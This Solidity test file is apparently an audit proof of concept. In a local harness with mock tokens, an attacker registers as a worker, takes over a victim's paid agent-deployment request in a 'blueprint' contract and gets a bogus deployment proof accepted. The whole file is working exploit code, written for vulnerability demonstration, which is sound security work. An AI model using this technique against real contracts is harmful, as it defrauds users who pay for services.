// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_467_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        uint256 cost = 100 ether;
        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xBAD);

        // Normal admin setup: enable payment token and set agent creation cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);

        // Victim funds and approves the protocol for normal agent creation payment.
        mockToken.mint(victim, cost);
        vm.prank(victim);
        mockToken.approve(address(blueprint), cost);

        address feeWallet = blueprint.feeCollectionWalletAddress();
        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 feeBefore = mockToken.balanceOf(feeWallet);

        // Register watched addresses before any payment moves.
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("L07-project");
        string memory base64Proposal = "base64Proposal";
        string memory serverURL = "https://example.com";

        // Victim pays for a public deployment request.
        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(
            pid,
            base64Proposal,
            address(0),
            serverURL,
            address(mockToken)
        );

        // Attacker registers as a worker, accepts the paid request, and submits bogus proof.
        vm.startPrank(attacker);
        blueprint.setWorkerPublicKey(hex"deadbeef");
        bool accepted = blueprint.submitDeploymentRequest(pid, requestID);
        assertTrue(accepted, "attacker could not accept deployment request");
        blueprint.submitProofOfDeployment(pid, requestID, "bogusProof");
        vm.stopPrank();

        // Harmful outcome: victim paid, fee wallet received funds, and bogus proof is accepted.
        assertEq(mockToken.balanceOf(victim), victimBefore - cost, "victim did not lose funds");
        assertEq(mockToken.balanceOf(feeWallet), feeBefore + cost, "fee wallet did not receive payment");
        assertEq(blueprint.getDeploymentProof(requestID), "bogusProof", "bogus proof was not accepted");
    }
}
